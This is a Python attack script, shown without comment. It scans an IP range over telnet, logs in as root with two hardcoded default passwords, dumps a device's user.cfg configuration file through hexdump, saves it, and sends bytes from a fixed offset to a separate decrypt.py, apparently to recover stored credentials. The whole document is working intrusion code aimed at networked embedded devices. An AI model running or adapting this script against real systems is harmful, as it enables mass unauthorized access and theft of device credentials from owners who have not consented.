#!/usr/bin/env python3
import telnetlib
import sys
import subprocess
import ipaddress
import time

PASSWORDS = ["wabjtam", "ilovebv"]
TIMEOUT = 10

HEXDUMP_CMD = (
    "cat /mnt/config/cfg/user.cfg | hexdump -v -C | "
    "awk '{for(i=2;i<=NF;i++) {if($i ~ /^\\|/) break; printf \"\\\\x%s\", $i}}'"
)


def try_login(tn, password):
    tn.read_until(b"login: ", timeout=TIMEOUT)
    tn.write(b"root\n")
    tn.read_until(b"Password: ", timeout=TIMEOUT)
    tn.write(password.encode() + b"\n")
    idx, _, _ = tn.expect([b"#", b"$", b"login:"], timeout=TIMEOUT)
    return idx != 2


def fetch_file(ip, password):
    try:
        tn = telnetlib.Telnet(ip, timeout=TIMEOUT)
    except Exception:
        return None

    if not try_login(tn, password):
        try:
            tn.close()
        except Exception:
            pass
        return None

    tn.write(HEXDUMP_CMD.encode() + b"\n")
    time.sleep(2)
    raw = tn.read_very_eager().decode(errors="replace")
    tn.write(b"exit\n")
    tn.close()

    lines = []
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("\\x"):
            lines.append(line)

    encoded = "".join(lines)
    if not encoded:
        return None

    try:
        data = bytes(encoded, "utf-8").decode("unicode_escape").encode("latin-1")
    except Exception:
        return None

    return data


def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <ip-or-range> [output_dir]")
        sys.exit(1)

    target = sys.argv[1]
    out_dir = sys.argv[2] if len(sys.argv) > 2 else "."

    try:
        network = ipaddress.ip_network(target, strict=False)
        hosts = list(network.hosts())
    except ValueError:
        hosts = [ipaddress.ip_address(target)]

    for host in hosts:
        ip = str(host)
        print(f"[*] {ip}", end=" ")
        data = None
        for pw in PASSWORDS:
            data = fetch_file(ip, pw)
            if data is not None:
                print(f"OK (pw={pw})", end=" ")
                break
        else:
            print("FAILED")
            continue

        out_path = f"{out_dir}/{ip}_user.cfg"
        with open(out_path, "wb") as f:
            f.write(data)

        offset = 0x5C
        chunk = data[offset:offset + 8]
        hex_str = " ".join(f"{b:02x}" for b in chunk)
        print(f"=> {out_path} ({len(data)} bytes) [0x5C+8]: {hex_str}")

        result = subprocess.run([sys.executable, "decrypt.py", hex_str], capture_output=True, text=True)
        if result.stdout.strip():
            print(f"  decrypted: {result.stdout.strip()}")


if __name__ == "__main__":
    main()
